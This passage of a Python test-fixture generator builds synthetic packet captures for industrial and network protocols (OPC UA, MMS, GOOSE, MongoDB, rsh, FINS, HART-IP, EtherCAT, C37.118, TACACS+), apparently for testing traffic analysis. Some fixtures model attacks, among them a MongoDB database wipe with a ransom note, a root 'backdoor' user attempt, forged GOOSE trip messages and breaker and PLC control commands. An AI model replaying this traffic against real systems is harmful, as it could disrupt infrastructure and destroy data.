_UA_NULL_EXTOBJ = b'\x00\x00\x00'


def _ua_request_header(handle):
    return _ua_node(0, 0) + struct.pack('<qII', 0, handle, 0) + _ua_string(None) + struct.pack('<I', 0) + _UA_NULL_EXTOBJ


def _ua_response_header(handle, result=0):
    return struct.pack('<qII', 0, handle, result) + b'\x00' + struct.pack('<i', -1) + _UA_NULL_EXTOBJ


def _ua_message(kind, header, body):
    return kind + b'F' + struct.pack('<I', 8 + len(header) + len(body)) + header + body


def _ua_msg(service, request_id, body):
    header = struct.pack('<IIII', 7, 1, request_id + 1, request_id)
    return _ua_message(b'MSG', header, struct.pack('<BBH', 0x01, 0, service) + body)


def opcua_packets():
    hello = _ua_message(b'HEL', b'', struct.pack('<IIIII', 0, 65536, 65536, 0, 0) + _ua_string(_OPCUA_ENDPOINT))
    ack = _ua_message(b'ACK', b'', struct.pack('<IIIII', 0, 65536, 65536, 0, 0))
    opn_header = struct.pack('<I', 0) + _ua_string('http://opcfoundation.org/UA/SecurityPolicy#None') \
        + _ua_string(None) + _ua_string(None) + struct.pack('<II', 1, 1)
    open_request = _ua_message(b'OPN', opn_header, struct.pack('<BBH', 0x01, 0, 446) + _ua_request_header(1)
                               + struct.pack('<III', 0, 0, 1) + _ua_string(b'') + struct.pack('<I', 3600000))
    open_response = _ua_message(b'OPN', opn_header, struct.pack('<BBH', 0x01, 0, 449) + _ua_response_header(1)
                                + struct.pack('<IIIqI', 0, 7, 1, 0, 3600000) + _ua_string(b''))
    client = (_ua_string('urn:fixture:client') + _ua_string('urn:fixture') + b'\x02' + _ua_string('Fixture Client')
              + struct.pack('<I', 1) + _ua_string(None) + _ua_string(None) + struct.pack('<i', 0))
    create = _ua_msg(461, 2, _ua_request_header(2) + client + _ua_string(None) + _ua_string(_OPCUA_ENDPOINT)
                     + _ua_string('Fixture Session') + _ua_string(None) + _ua_string(None) + struct.pack('<dI', 60000.0, 0))
    create_response = _ua_msg(464, 2, _ua_response_header(2) + _ua_node(1, 1001) + _ua_node(1, 1002)
                              + struct.pack('<d', 60000.0) + _ua_string(None) + _ua_string(None)
                              + struct.pack('<ii', 0, 0) + _ua_string(None) + _ua_string(None) + struct.pack('<I', 0))
    token = _ua_string('username-policy') + _ua_string('user1') + _ua_string(b's3cret') + _ua_string(None)
    activate = _ua_msg(467, 3, _ua_request_header(3) + _ua_string(None) + _ua_string(None) + struct.pack('<ii', 0, 0)
                       + _ua_node(0, 324) + b'\x01' + struct.pack('<i', len(token)) + token
                       + _ua_string(None) + _ua_string(None))
    activate_response = _ua_msg(470, 3, _ua_response_header(3) + _ua_string(None) + struct.pack('<ii', 0, 0))
    write = _ua_msg(673, 4, _ua_request_header(4) + struct.pack('<i', 1) + _ua_node(1, 'the.answer')
                    + struct.pack('<I', 13) + _ua_string(None) + b'\x01' + b'\x06' + struct.pack('<i', 42))
    write_response = _ua_msg(676, 4, _ua_response_header(4) + struct.pack('<iI', 1, 0) + struct.pack('<i', 0))
    call = _ua_msg(712, 5, _ua_request_header(5) + struct.pack('<i', 1) + _ua_node(0, 85) + _ua_node(1, 62541)
                   + struct.pack('<i', 1) + b'\x0c' + _ua_string('Hello'))
    call_response = _ua_msg(715, 5, _ua_response_header(5) + struct.pack('<i', 1) + struct.pack('<I', 0x80340000)
                            + struct.pack('<iii', -1, -1, -1) + struct.pack('<i', -1))
    read = _ua_msg(631, 6, _ua_request_header(6) + struct.pack('<dI', 0.0, 0) + struct.pack('<i', 1)
                   + _ua_node(1, 'the.answer') + struct.pack('<I', 13) + _ua_string(None) + struct.pack('<H', 0)
                   + _ua_string(None))
    read_response = _ua_msg(634, 6, _ua_response_header(6) + struct.pack('<i', 1) + b'\x01' + b'\x06'
                            + struct.pack('<i', 42) + struct.pack('<i', 0))
    publish = _ua_msg(826, 7, _ua_request_header(7) + struct.pack('<i', 0))
    fault = _ua_msg(397, 7, _ua_response_header(7, 0x80790000))
    close = _ua_msg(473, 8, _ua_request_header(8) + b'\x01')
    close_response = _ua_msg(476, 8, _ua_response_header(8))
    segments = [(True, hello), (False, ack), (True, open_request), (False, open_response), (True, create),
                (False, create_response), (True, activate), (False, activate_response), (True, write),
                (False, write_response), (True, call), (False, call_response), (True, read), (False, read_response),
                (True, publish), (False, fault), (True, close), (False, close_response)]
    return tcp_segments(CLIENT, OPCUA_SERVER, 48400, 4840, segments)


def write_opcua_pcap(path):
    write_pcap(path, opcua_packets())


# ---------------------------------------------------------------- MMS
#
# A SCADA client (CLIENT:49152) and a relay (MMS_SERVER:102). The OSI
# connection (COTP connect, session connect carrying the presentation and
# ACSE association with MMS initiate, and its accept) is a real ICCP
# client's and server's, from ITI's IEC 61850 samples - it names the
# presentation context that carries MMS (mms_packets_mid_association
# leaves it out, as a capture that starts later would). Then: a read of
# IED1LD0/LLN0$ST$Mod$stVal (1), Identify (Fixture Vendor, Fixture Relay,
# 1.2), a write to XCBR1$CO$Pos$Oper (an operate, success), a write to
# XCBR1$CO$Pos$SBOw (a select, refused object-access-denied), a stop of
# program Fixture_App refused (vmd-state: 2), an information report, and
# conclude.

MMS_SERVER = '10.1.0.102'


def _ber_tlv(tag, value):
    """BER: a tag (one byte, or bytes for a high tag number) and length."""
    n = len(value)
    length = bytes([n]) if n < 128 else bytes([0x80 | ((n.bit_length() + 7) // 8)]) + n.to_bytes((n.bit_length() + 7) // 8, 'big')
    return (tag if isinstance(tag, bytes) else bytes([tag])) + length + value


def _mms_tpkt(mms):
    """An MMS PDU in a COTP data TPDU, session give-tokens and data SPDUs,
    and presentation user data (context 3, MMS)."""
    pdv = _ber_tlv(0x61, _ber_tlv(0x30, b'\x02\x01\x03' + _ber_tlv(0xa0, mms)))
    payload = b'\x02\xf0\x80' + b'\x01\x00\x01\x00' + pdv
    return struct.pack('!BBH', 3, 0, 4 + len(payload)) + payload


def _mms_name(domain, item):
    return _ber_tlv(0xa1, _ber_tlv(0x1a, domain.encode()) + _ber_tlv(0x1a, item.encode()))


def _mms_variable(domain, item):
    return _ber_tlv(0xa0, _ber_tlv(0x30, _ber_tlv(0xa0, _mms_name(domain, item))))


def _mms_request(invoke, service):
    return _ber_tlv(0xa0, b'\x02\x01' + bytes([invoke]) + service)


def _mms_response(invoke, service):
    return _ber_tlv(0xa1, b'\x02\x01' + bytes([invoke]) + service)


def mms_packets():
    cr = bytes.fromhex('0300001611e00000b00100c0010ac1020001c2020002')
    cc = bytes.fromhex('0300000e09d0b001180200c0010a')
    associate = bytes.fromhex(
        '030000c502f0800dbc0506130100160102140200023302000134020002c1a63181a3a003800101a2819b800207808104000000018204'
        '00000002a423300f0201010604520100013004060251013010020103060528ca220201300406025101880206006160305e020101a059'
        '605780020780a107060528ca220101a20406022902a303020102a60406022901a703020101be32283006025101020103a027a8258002'
        '7d00810114820114830104a416800101810305fb00820c036e1d000000000064000198')
    accept = bytes.fromhex(
        '0300009e02f0800e95050613010016010214020002c187318184a003800101a27d80020780830400000002a512300780010081025101'
        '300780010081025101615d305b020101a056615480020780a107060528ca220101a203020100a305a103020100a40406022902a50302'
        '0102be2e282c020103a027a92580027d00810114820114830104a416800101810305fb00820c036e1d000000000064000198')
    read = _mms_request(1, _ber_tlv(0xa4, _ber_tlv(0xa1, _mms_variable('IED1LD0', 'LLN0$ST$Mod$stVal'))))
    read_response = _mms_response(1, _ber_tlv(0xa4, _ber_tlv(0xa1, b'\x85\x01\x01')))
    identify = _mms_request(2, b'\x82\x00')
    identify_response = _mms_response(2, _ber_tlv(0xa2, _ber_tlv(0x80, b'Fixture Vendor') + _ber_tlv(0x81, b'Fixture Relay')
                                                  + _ber_tlv(0x82, b'1.2')))
    operate_value = _ber_tlv(0xa0, _ber_tlv(0xa2, b'\x83\x01\xff' + b'\x85\x01\x00'))
    operate = _mms_request(3, _ber_tlv(0xa5, _mms_variable('IED1LD0', 'XCBR1$CO$Pos$Oper') + operate_value))
    operate_response = _mms_response(3, _ber_tlv(0xa5, b'\x81\x00'))
    select = _mms_request(4, _ber_tlv(0xa5, _mms_variable('IED1LD0', 'XCBR1$CO$Pos$SBOw') + operate_value))
    select_response = _mms_response(4, _ber_tlv(0xa5, b'\x80\x01\x03'))
    stop = _mms_request(5, _ber_tlv(b'\xbf\x29', _ber_tlv(0x80, b'Fixture_App')))
    stop_error = _ber_tlv(0xa2, b'\x80\x01\x05' + _ber_tlv(0xa2, _ber_tlv(0xa0, b'\x80\x01\x02')))
    report = _ber_tlv(0xa3, _ber_tlv(0xa0, _ber_tlv(0xa1, _mms_name('IED1LD0', 'LLN0$dsTrips'))
                                     + _ber_tlv(0xa0, b'\x85\x01\x07')))
    segments = [(True, cr), (False, cc), (True, associate), (False, accept)] + [
        (client, _mms_tpkt(pdu)) for client, pdu in (
            (True, read), (False, read_response), (True, identify), (False, identify_response),
            (True, operate), (False, operate_response), (True, select), (False, select_response),
            (True, stop), (False, stop_error), (False, report), (True, b'\x8b\x00'), (False, b'\x8c\x00'))]
    return tcp_segments(CLIENT, MMS_SERVER, 49152, 102, segments)


def write_mms_pcap(path):
    write_pcap(path, mms_packets())


def mms_packets_mid_association():
    """The same MMS connection captured from after its association
    opened: no TCP handshake, COTP connect or association - just the MMS
    exchanges and the close."""
    return mms_packets()[7:]


# ---------------------------------------------------------------- GOOSE
#
# One relay (GOOSE_PUBLISHER) publishing control block LD0/LLN0$GO$gcb1:
# state 1 sent three times (heartbeat), state 2 with its trip value turned
# true, then stNum jumping to 10 and falling back to 1 - what a forged
# publisher looks like next to the real one.

GOOSE_PUBLISHER = '00:30:a7:00:00:01'
_GOOSE_DEST = bytes.fromhex('010ccd010001')


def _ber(tag, value):
    return bytes([tag, len(value)]) + value


def _goose(stnum, sqnum, trip):
    data = _ber(0x83, b'\x01' if trip else b'\x00') + _ber(0x84, b'\x06\x40') + _ber(0x85, b'\x07')
    pdu = (_ber(0x80, b'IED1LD0/LLN0$GO$gcb1') + _ber(0x81, b'\x07\xd0') + _ber(0x82, b'IED1LD0/LLN0$Trips')
           + _ber(0x83, b'Trips') + _ber(0x84, b'\x65\x53\xf1\x00\x00\x00\x00\x0a')
           + _ber(0x85, bytes([stnum])) + _ber(0x86, bytes([sqnum])) + _ber(0x87, b'\x00')
           + _ber(0x88, b'\x01') + _ber(0x89, b'\x00') + _ber(0x8a, b'\x03') + _ber(0xab, data))
    apdu = _ber(0x61, pdu)
    header = struct.pack('!HHHH', 0x0001, 8 + len(apdu), 0, 0)
    return _GOOSE_DEST + bytes.fromhex(GOOSE_PUBLISHER.replace(':', '')) + struct.pack('!H', 0x88b8) + header + apdu


def goose_packets():
    return [_goose(1, 0, False), _goose(1, 1, False), _goose(1, 2, False), _goose(2, 0, True),
            _goose(10, 0, True), _goose(1, 0, False)]


def write_goose_pcap(path):
    write_pcap(path, goose_packets())


# ---------------------------------------------------------------- MongoDB
#
# An open MongoDB server (MONGO_SERVER:27017). One client (CLIENT:50000,
# PyMongo) says isMaster by OP_QUERY, then by OP_MSG asks the version
# (6.0.5), lists the databases (admin, shop), drops shop, and inserts a
# ransom note into READ_ME_TO_RECOVER_YOUR_DATA.README - all answered ok,
# with no login. Another (CLIENT:50001) tries SCRAM-SHA-256 as alice
# (refused), then createUser backdoor with role root (refused, unauthorized).

MONGO_SERVER = '10.1.0.27'


def _bson(*elements):
    body = b''
    for name, value in elements:
        key = name.encode() + b'\x00'
        if isinstance(value, bool):
            body += b'\x08' + key + (b'\x01' if value else b'\x00')
        elif isinstance(value, int):
            body += b'\x10' + key + struct.pack('<i', value)
        elif isinstance(value, float):
            body += b'\x01' + key + struct.pack('<d', value)
        elif isinstance(value, str):
            data = value.encode() + b'\x00'
            body += b'\x02' + key + struct.pack('<i', len(data)) + data
        elif isinstance(value, bytes):
            body += b'\x05' + key + struct.pack('<iB', len(value), 0) + value
        elif isinstance(value, list):
            body += b'\x04' + key + _bson(*[(str(i), v) for i, v in enumerate(value)])
        else:                          # a subdocument, as a tuple of pairs
            body += b'\x03' + key + _bson(*value)
    return struct.pack('<i', 4 + len(body) + 1) + body + b'\x00'


def _mongo_message(opcode, request_id, response_to, payload):
    return struct.pack('<iiii', 16 + len(payload), request_id, response_to, opcode) + payload


def _mongo_query(request_id, namespace, doc):
    return _mongo_message(2004, request_id, 0, struct.pack('<i', 0) + namespace.encode() + b'\x00'
                          + struct.pack('<ii', 0, -1) + doc)


def _mongo_reply(request_id, doc):
    return _mongo_message(1, 1000 + request_id, request_id, struct.pack('<iqii', 0, 0, 0, 1) + doc)


def _mongo_msg(request_id, response_to, doc, sequence=None):
    sections = b'\x00' + doc
    if sequence:
        identifier, docs = sequence
        data = identifier.encode() + b'\x00' + b''.join(docs)
        sections += b'\x01' + struct.pack('<i', 4 + len(data)) + data
    return _mongo_message(2013, request_id, response_to, struct.pack('<I', 0) + sections)


def mongodb_packets():
    ok = ('ok', 1.0)
    client = (('driver', (('name', 'PyMongo'), ('version', '4.6.3'))),
              ('os', (('type', 'Linux'), ('name', 'Linux'), ('version', '6.1.0'))), ('platform', 'CPython 3.11.2'))
    note = _bson(('content', 'All your data is backed up. Send 0.01 BTC to 1AbcFixture to recover it.'),
                 ('email', 'recover@example.net'))
    attacker = [
        (True, _mongo_query(1, 'admin.$cmd', _bson(('isMaster', 1), ('client', client)))),
        (False, _mongo_reply(1, _bson(('ismaster', True), ('maxWireVersion', 17), ok))),
        (True, _mongo_msg(2, 0, _bson(('buildInfo', 1), ('$db', 'admin')))),
        (False, _mongo_msg(1002, 2, _bson(('version', '6.0.5'), ok))),
        (True, _mongo_msg(3, 0, _bson(('listDatabases', 1), ('$db', 'admin')))),
        (False, _mongo_msg(1003, 3, _bson(('databases', [(('name', 'admin'), ('sizeOnDisk', 40960)),
                                                          (('name', 'shop'), ('sizeOnDisk', 81920))]), ok))),
        (True, _mongo_msg(4, 0, _bson(('dropDatabase', 1), ('$db', 'shop')))),
        (False, _mongo_msg(1004, 4, _bson(('dropped', 'shop'), ok))),
        (True, _mongo_msg(5, 0, _bson(('insert', 'README'), ('$db', 'READ_ME_TO_RECOVER_YOUR_DATA')),
                          sequence=('documents', [note]))),
        (False, _mongo_msg(1005, 5, _bson(('n', 1), ok))),
    ]
    refused = ('ok', 0.0)
    login = [
        (True, _mongo_msg(6, 0, _bson(('saslStart', 1), ('mechanism', 'SCRAM-SHA-256'),
                                      ('payload', b'n,,n=alice,r=fixturenonce'), ('$db', 'admin')))),
        (False, _mongo_msg(1006, 6, _bson(('conversationId', 1), ('done', False), ('payload', b'r=fixturenonce1,s=c2FsdA==,i=15000'), ok))),
        (True, _mongo_msg(7, 0, _bson(('saslContinue', 1), ('conversationId', 1), ('payload', b'c=biws,r=fixturenonce1,p=proof'),
                                      ('$db', 'admin')))),
        (False, _mongo_msg(1007, 7, _bson(refused, ('errmsg', 'Authentication failed.'), ('code', 18),
                                          ('codeName', 'AuthenticationFailed')))),
        (True, _mongo_msg(8, 0, _bson(('createUser', 'backdoor'), ('pwd', 'hunter2'),
                                      ('roles', [(('role', 'root'), ('db', 'admin'))]), ('$db', 'admin')))),
        (False, _mongo_msg(1008, 8, _bson(refused, ('errmsg', 'command createUser requires authentication'), ('code', 13),
                                          ('codeName', 'Unauthorized')))),
    ]
    return (tcp_segments(CLIENT, MONGO_SERVER, 50000, 27017, attacker)
            + tcp_segments(CLIENT, MONGO_SERVER, 50001, 27017, login))


def write_mongodb_pcap(path):
    write_pcap(path, mongodb_packets())


# ---------------------------------------------------------------- rsh, rlogin, rexec
#
# One host (RSH_SERVER) running all three. alice runs `id; uname -a` as
# root over rsh (accepted, with its output); operator's rexec of a reboot
# is refused (Login incorrect); bob logs in over rlogin, types his password
# at the prompt, then ls and exit; and a scanner sends rsh an HTTP request,
# which it answers with an error.

RSH_SERVER = '10.1.0.51'


def rsh_packets():
    rsh = [(True, b'0\x00alice\x00root\x00id; uname -a\x00'), (False, b'\x00'),
           (False, b'uid=0(root) gid=0(root) groups=0(root)\nLinux plc 5.10.0\n')]
    rexec = [(True, b'0\x00operator\x00s3cret\x00shutdown -r now\x00'), (False, b'\x01Login incorrect.\n')]
    rlogin = [(True, b'\x00bob\x00bob\x00xterm/38400\x00'), (False, b'\x00'), (False, b'Password: '),
              (True, b'hunter2\r'), (False, b'\r\nLast login: Mon Nov  2 09:00\r\n$ '), (True, b'ls\r'),
              (False, b'ls\r\nnotes.txt\r\n$ '), (True, b'exit\r')]
    probe = [(True, b'GET / HTTP/1.0\r\n\r\n'), (False, b'\x01Can not make pipe\n')]
    return (tcp_segments(CLIENT, RSH_SERVER, 1022, 514, rsh) + tcp_segments(CLIENT, RSH_SERVER, 1023, 512, rexec)
            + tcp_segments(CLIENT, RSH_SERVER, 1021, 513, rlogin) + tcp_segments(CLIENT, RSH_SERVER, 40000, 514, probe))


def write_rsh_pcap(path):
    write_pcap(path, rsh_packets())


# ---------------------------------------------------------------- Omron FINS
#
# FINS_STATION (node 10) and FINS_PLC (node 1), over UDP 9600: a Controller
# Data Read (a CJ2M-CPU31, version 02.01), a DM read, a DM write, a switch
# to MONITOR mode, a Stop the PLC refuses, and a Program Area Protect
# Clear with the wrong password. Over FINS/TCP, CLIENT:41900 exchanges
# node addresses and forces a CIO word. FINS_SCANNER's Controller Data
# Read (source node 99, as internet scanners send it) gets no answer.

FINS_STATION, FINS_PLC, FINS_SCANNER = '10.1.0.83', '10.1.0.84', '10.1.0.85'


def _fins(command, sid, data=b'', response=None, dst=1, src=10):
    if response is None:
        header = bytes([0x80, 0, 2, 0, dst, 0, 0, src, 0, sid])
        return header + struct.pack('!H', command) + data
    return bytes([0xc0, 0, 2, 0, src, 0, 0, dst, 0, sid]) + struct.pack('!HH', command, response) + data


def _fins_tcp(command, data):
    return b'FINS' + struct.pack('!III', 8 + len(data), command, 0) + data


def fins_packets():
    model = b'CJ2M-CPU31'.ljust(20) + b'02.01'.ljust(20) + b'\x00' * 40 + bytes(12)
    udp = [(_fins(0x0501, 1), _fins(0x0501, 1, model, 0)),
           (_fins(0x0101, 2, b'\x82\x00\x64\x00\x00\x02'), _fins(0x0101, 2, b'\x12\x34\x56\x78', 0)),
           (_fins(0x0102, 3, b'\x82\x00\x64\x00\x00\x02\xff\xff\x00\x01'), _fins(0x0102, 3, b'', 0)),
           (_fins(0x0401, 4, b'\xff\xff\x02'), _fins(0x0401, 4, b'', 0)),
           (_fins(0x0402, 5, b'\xff\xff'), _fins(0x0402, 5, b'', 0x2201)),
           (_fins(0x0305, 6, b'\xff\xff\x00\x00\x00\x00\x00\xff\xff\xff\xff' + b'1234'), _fins(0x0305, 6, b'', 0x2602))]
    packets = []
    for request, reply in udp:
        packets += [_udp_packet(FINS_STATION, FINS_PLC, 9600, 9600, request), _udp_packet(FINS_PLC, FINS_STATION, 9600, 9600, reply)]
    packets.append(_udp_packet(FINS_SCANNER, FINS_PLC, 41950, 9600, _fins(0x0501, 0, src=99, dst=0)))
    tcp = [(True, _fins_tcp(0, b'\x00\x00\x00\x00')), (False, _fins_tcp(1, b'\x00\x00\x00\x0b\x00\x00\x00\x01')),
           (True, _fins_tcp(2, _fins(0x2301, 7, b'\x00\x01\x00\x01\xb0\x00\x0a\x00', src=11))),
           (False, _fins_tcp(2, _fins(0x2301, 7, b'', 0, src=11)))]
    return packets + tcp_segments(CLIENT, FINS_PLC, 41900, 9600, tcp)


def write_fins_pcap(path):
    write_pcap(path, fins_packets())


# ---------------------------------------------------------------- HART-IP
#
# HART_HOST:41960 opens a TCP session with HART_GATEWAY as a primary
# master and asks its device for its identity (by polling address 0: a
# Rosemount-made type 0x264e, ID 0000d2), its tag (PT-101) and its PV;
# writes its tag (to PT-1O1), puts its loop current at a fixed 20 mA and
# asks for a device reset, which the device refuses (access restricted).
# HART_SCANNER's UDP Session Initiate gets no answer, nor does a scanner's
# text template that tshark takes for HART-IP.

HART_HOST, HART_GATEWAY, HART_SCANNER = '10.1.0.86', '10.1.0.87', '10.1.0.88'
_HART_LONG = bytes.fromhex('a64e0000d2')        # (the primary master bit set)


def _hart_ip(kind, message, seq, body=b'', status=0):
    return struct.pack('!BBBBHH', 1, kind, message, status, seq, 8 + len(body)) + body


def _hart_frame(delimiter, address, command, data):
    frame = bytes([delimiter]) + address + bytes([command, len(data)]) + data
    return frame + bytes([functools.reduce(lambda a, b: a ^ b, frame)])


def _hart_packed(text, length):
    bits = ''.join(format(ord(c) & 0x3f, '06b') for c in text.ljust(length * 4 // 3))
    return int(bits, 2).to_bytes(length, 'big')


def hart_ip_packets():
    identity = (b'\xfe\x26\x4e\x05\x07\x04\x01\x0e\x0c\x00\x00\xd2\x05\x02\x00\x02\xd0\x00\x26\x00\x26\x84')
    request = lambda seq, command, data=b'', short=False: _hart_ip(0, 3, seq, _hart_frame(
        0x02 if short else 0x82, b'\x80' if short else _HART_LONG, command, data))
    reply = lambda seq, command, data=b'', code=0, short=False: _hart_ip(1, 3, seq, _hart_frame(
        0x06 if short else 0x86, b'\x80' if short else _HART_LONG, command, bytes([code, 0]) + data))
    tag = _hart_packed('PT-101', 6) + _hart_packed('PRESSURE', 12) + b'\x01\x0b\x7e'
    session = [(True, _hart_ip(0, 0, 1, b'\x01\x00\x00\xea\x60')), (False, _hart_ip(1, 0, 1, b'\x01\x00\x00\xea\x60')),
               (True, request(2, 0, short=True)), (False, reply(2, 0, identity, short=True)),
               (True, request(3, 13)), (False, reply(3, 13, tag)),
               (True, request(4, 1)), (False, reply(4, 1, b'\x0c' + struct.pack('!f', 4.25))),
               (True, request(5, 18, _hart_packed('PT-1O1', 6) + _hart_packed('PRESSURE', 12) + b'\x01\x0b\x7e')),
               (False, reply(5, 18, _hart_packed('PT-1O1', 6) + _hart_packed('PRESSURE', 12) + b'\x01\x0b\x7e')),
               (True, request(6, 40, struct.pack('!f', 20.0))), (False, reply(6, 40, struct.pack('!f', 20.0))),
               (True, request(7, 42)), (False, reply(7, 42, code=16)),
               (True, _hart_ip(0, 1, 8)), (False, _hart_ip(1, 1, 8))]
    return (tcp_segments(HART_HOST, HART_GATEWAY, 41960, 5094, session)
            + [_udp_packet(HART_SCANNER, HART_GATEWAY, 41970, 5094, _hart_ip(0, 0, 1, b'\x01\x00\x00\xea\x60')),
               _udp_packet(HART_SCANNER, HART_GATEWAY, 23318, 5094,
                           bytes.fromhex('7b01001631333931313131313131327b7b2e69707d7d7b7b2e706f72747d7d7b'))])


def write_hart_ip_pcap(path):
    write_pcap(path, hart_ip_packets())


# ---------------------------------------------------------------- EtherCAT
#
# An EtherCAT master (ECAT_MASTER) on its segment, each frame captured
# going out and coming back (the source MAC's locally administered bit
# set, the working counters counted up by the slaves): a broadcast read of
# AL Status that three slaves answer, the slaves sent to INIT, slave
# 0x1001's EEPROM written, a firmware file sent to it over FoE, and the
# slaves sent to OP. ECAT_SCANNER's broadcast read over UDP 34980 - as
# internet scanners send it - gets no answer.

ECAT_MASTER, ECAT_SCANNER = '00:14:4f:23:98:cf', '10.1.0.99'


def _ecat_datagram(command, adp, ado, data, wkc=0, more=False):
    return struct.pack('<BBHHHH', command, 0, adp, ado, len(data) | (0x8000 if more else 0), 0) + data + struct.pack('<H', wkc)


def _ecat_frame(datagrams, back=False):
    payload = b''.join(datagrams)
    src = bytes.fromhex(ECAT_MASTER.replace(':', ''))
    if back:
        src = bytes([src[0] | 0x02]) + src[1:]
    frame = b'\xff' * 6 + src + b'\x88\xa4' + struct.pack('<H', len(payload) | 0x1000) + payload
    return frame + b'\x00' * max(0, 60 - len(frame))


def ecat_packets():
    foe = b'\x02\x00' + struct.pack('<I', 0) + b'firmware.efw'
    mailbox = struct.pack('<HHBB', len(foe), 0, 0, 0x14) + foe
    # (command, slave, register, data, the working counter back: every slave, or the one addressed)
    steps = [(7, 0, 0x0130, b'\x00\x00', 3), (8, 0, 0x0120, b'\x11\x00', 3),
             (5, 0x1001, 0x0502, b'\x01\x02\x00\x00\x10\x00', 1), (5, 0x1001, 0x1000, mailbox, 1),
             (8, 0, 0x0120, b'\x08\x00', 3)]
    frames = []
    for command, slave, register, data, wkc in steps:
        frames += [_ecat_frame([_ecat_datagram(command, slave, register, data)]),
                   _ecat_frame([_ecat_datagram(command, slave, register, data, wkc)], back=True)]
    probe = b'\x0e\x10' + _ecat_datagram(7, 0, 0x0130, b'\x00\x00') + b'\x00' * 30
    return frames + [_udp_packet(ECAT_SCANNER, '10.1.0.100', 34980, 34980, probe)]


def write_ecat_pcap(path):
    write_pcap(path, ecat_packets())


# ---------------------------------------------------------------- C37.118
#
# Shaped on pyPMU's PMU and PDC talking: a PDC (CLIENT:42200) asks
# SYNPHASOR_PMU (stream 1410, station "Substation B PMU", ID 7734: three
# voltage phasors, an analog, 16 breaker statuses, 60 Hz, 30 frames a
# second) for its header and configuration, turns its data on - five
# frames, one saying the PMU lost GPS time sync, one a trigger - and off.

SYNPHASOR_PMU = '10.1.0.98'


def _c37_crc(data):
    crc = 0xffff
    for byte in data:
        crc ^= byte << 8
        for _ in range(8):
            crc = (crc << 1) ^ 0x1021 if crc & 0x8000 else crc << 1
            crc &= 0xffff
    return crc


def _c37(kind, body, stream=1410, soc=1700000000, fracsec=0):
    frame = struct.pack('!HHHII', 0xaa01 | kind << 4, 14 + len(body) + 2, stream, soc, fracsec) + body
    return frame + struct.pack('!H', _c37_crc(frame))


def synphasor_packets():
    name = lambda text: text.encode().ljust(16)[:16]
    labels = ['VA', 'VB', 'VC', 'ANALOG1'] + [f'BREAKER {i} STATUS' for i in range(1, 17)]
    config = (struct.pack('!IH', 1000000, 1) + name('Substation B PMU') + struct.pack('!HHHHH', 7734, 0x0004, 3, 1, 1)
              + b''.join(name(n) for n in labels) + struct.pack('!III', 915527, 915527, 915527) + struct.pack('!I', 0x01000001)
              + struct.pack('!HH', 0x0000, 0xffff) + struct.pack('!HH', 0, 1) + struct.pack('!h', 30))
    data = lambda stat, n: _c37(0, struct.pack('!H', stat) + struct.pack('!hhhhhh', 14635, 0, -7318, -12676, -7318, 12675)
                                + struct.pack('!hh', 2500, 0) + struct.pack('!f', 9.91) + struct.pack('!H', 1), fracsec=n * 33333)
    command = lambda code: _c37(4, struct.pack('!H', code))
    exchange = [(True, command(3)), (False, _c37(1, b'Hello I am a PMU at Substation B')),
                (True, command(5)), (False, _c37(3, config)), (True, command(2))]
    exchange += [(False, data(stat, n)) for n, stat in enumerate((0, 0, 0x2000, 0x0800, 0))]
    exchange.append((True, command(1)))
    return tcp_segments(CLIENT, SYNPHASOR_PMU, 42200, 4712, exchange)


def write_synphasor_pcap(path):
    write_pcap(path, synphasor_packets())


# ---------------------------------------------------------------- TACACS+
#
# A router (TACACS_NAS) asks TACACS_SERVER over one unencrypted connection
# (port 49, single-connection): an ASCII login by admin on vty0 from
# 10.9.9.9 - username and password asked for and given, passed - then
# authorization for "show running-config" (passed) and "write erase"
# (failed), and accounting of the session's start. A second login, by
# guest with PAP, fails. Another router (TACACS_NAS2) talks to the server
# encrypted, as it should: its login and authorization show only as
# what they are.

TACACS_SERVER, TACACS_NAS, TACACS_NAS2 = '10.1.0.95', '10.1.0.96', '10.1.0.97'


def _tacacs(kind, seq, session, body, version=0xc0, flags=0x05):
    return struct.pack('!BBBBII', version, kind, seq, flags, session, len(body)) + body


def _tacacs_args(args):
    return bytes([len(a) for a in args]), b''.join(a.encode() for a in args)


def tacacs_packets():
    login, author1, author2, acct, pap = 0x1001, 0x1002, 0x1003, 0x1004, 0x1005
    start = struct.pack('!BBBBBBBB', 1, 1, 1, 1, 0, 4, 8, 0) + b'vty0' + b'10.9.9.9'
    reply = lambda status, msg, flags=0: struct.pack('!BBHH', status, flags, len(msg), 0) + msg.encode()
    cont = lambda text: struct.pack('!HHB', len(text), 0, 0) + text.encode()

    def author(session, command, status, args_back=()):
        args = ['service=shell', 'cmd=' + command.split()[0]] + ['cmd-arg=' + a for a in command.split()[1:]] + ['cmd-arg=<cr>']
        lens, data = _tacacs_args(args)
        request = struct.pack('!BBBBBBBB', 6, 15, 1, 1, 5, 4, 8, len(args)) + lens + b'admin' + b'vty0' + b'10.9.9.9' + data
        blens, bdata = _tacacs_args(args_back)
        answer = struct.pack('!BBHH', status, len(args_back), 0, 0) + blens + bdata
        return [(True, _tacacs(2, 1, session, request)), (False, _tacacs(2, 2, session, answer))]

    lens, data = _tacacs_args(['task_id=17', 'start_time=1700000000', 'service=shell'])
    accounting = struct.pack('!BBBBBBBBB', 0x02, 6, 15, 1, 1, 5, 4, 8, 3) + lens + b'admin' + b'vty0' + b'10.9.9.9' + data
    pap_start = struct.pack('!BBBBBBBB', 1, 1, 2, 1, 5, 4, 8, 7) + b'guest' + b'vty1' + b'10.9.9.9' + b'letmein'
    session = ([(True, _tacacs(1, 1, login, start)), (False, _tacacs(1, 2, login, reply(4, 'Username: '))),
                (True, _tacacs(1, 3, login, cont('admin'))), (False, _tacacs(1, 4, login, reply(5, 'Password: ', 1))),
                (True, _tacacs(1, 5, login, cont('Sup3rS3cret'))), (False, _tacacs(1, 6, login, reply(1, '')))]
               + author(author1, 'show running-config', 1) + author(author2, 'write erase', 0x10)
               + [(True, _tacacs(3, 1, acct, accounting)), (False, _tacacs(3, 2, acct, struct.pack('!HHB', 0, 0, 1)))]
               + [(True, _tacacs(1, 1, pap, pap_start, version=0xc1)),
                  (False, _tacacs(1, 2, pap, reply(2, 'Authentication failed'), version=0xc1))])
    noise = bytes(range(40))
    encrypted = [(True, _tacacs(1, 1, 0x2001, noise, flags=0x04)), (False, _tacacs(1, 2, 0x2001, noise[:16], flags=0x04)),
                 (True, _tacacs(2, 1, 0x2002, noise, flags=0x04)), (False, _tacacs(2, 2, 0x2002, noise[:8], flags=0x04))]
    return (tcp_segments(TACACS_NAS, TACACS_SERVER, 42100, 49, session)
